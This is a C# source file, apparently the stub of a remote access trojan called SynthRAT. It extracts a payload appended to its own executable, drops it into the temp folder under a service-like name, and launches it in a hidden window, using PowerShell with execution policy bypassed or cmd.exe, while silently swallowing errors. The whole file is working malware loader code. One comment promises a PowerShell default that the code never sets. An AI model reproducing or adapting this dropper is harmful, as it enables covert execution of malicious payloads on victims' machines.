// SynthRAT/windows/stub/Program.cs
using System;
using System.Diagnostics;
using System.IO;
using System.Linq;

namespace SynthRAT.Stub
{
    internal static class Program
    {
        private static readonly byte[] Magic = System.Text.Encoding.ASCII.GetBytes("SYNTHRAT_EMBED_V1");

        private static int Main(string[] args)
        {
            try
            {
                // 1. Read our own bytes
                var self = File.ReadAllBytes(Environment.ProcessPath!);
                // 2. Find the last occurrence of Magic (the trailer)
                int trailer = LastIndexOf(self, Magic);
                if (trailer < Magic.Length) return 1;
                // 3. Length sits 8 bytes before the trailer
                long len = BitConverter.ToInt64(self, trailer - 8);
                if (len <= 0 || len > 200L * 1024 * 1024) return 1;
                // 4. Payload starts at trailer - 8 - len
                int start = (int)(trailer - 8 - len);
                if (start < 0) return 1;
                var payload = new byte[len];
                Array.Copy(self, start, payload, 0, len);

                // 5. Decide extension by sniffing the first 2 bytes
                string ext = "bin";
                if (payload.Length > 2 && payload[0] == 'M' && payload[1] == 'Z') ext = "exe";
                else if (payload.Length > 2 && payload[0] == '#' && payload[1] == '!') ext = "sh";
                else if (payload.Length > 2 && payload[0] == 'P' && payload[1] == 'K') ext = "zip";
                // ...else default to ps1 if printable text

                // 6. Write to %TEMP% and run hidden
                var tmp = Path.Combine(Path.GetTempPath(), "svc_" + Guid.NewGuid().ToString("N").Substring(0, 8) + "." + ext);
                File.WriteAllBytes(tmp, payload);

                var psi = new ProcessStartInfo
                {
                    FileName = ext == "exe" ? tmp : (ext == "ps1" ? "powershell.exe" : "cmd.exe"),
                    Arguments = ext == "exe" ? "" : (ext == "ps1" ? $"-NoProfile -ExecutionPolicy Bypass -File \"{tmp}\"" : $"/c \"{tmp}\""),
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                };
                Process.Start(psi);
            }
            catch { /* swallow */ }
            return 0;
        }

        private static int LastIndexOf(byte[] haystack, byte[] needle)
        {
            for (int i = haystack.Length - needle.Length; i >= 0; i--)
            {
                bool ok = true;
                for (int j = 0; j < needle.Length; j++) if (haystack[i + j] != needle[j]) { ok = false; break; }
                if (ok) return i;
            }
            return -1;
        }
    }
}